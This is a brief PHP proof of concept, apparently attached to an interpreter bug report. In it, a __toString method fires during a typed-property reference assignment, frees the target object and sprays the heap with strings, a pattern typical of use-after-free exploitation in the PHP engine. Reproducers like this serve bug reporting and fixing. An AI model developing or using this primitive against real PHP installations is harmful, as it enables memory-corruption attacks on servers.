// source: corpus/issues/21897.md
<?php
class Target { public string $s = "init"; }
class Evil {
    public function __toString(): string {
        global $target;
        $target = null;
        for ($i = 0; $i < 400; $i++) $GLOBALS['spray'][] = str_repeat("B", 96);
        return "x";
    }
}
$target = new Target();
$src = new Evil();
$target->s = &$src;  // typed-ref assign → zend_verify_prop_assignable_by_ref → __toString
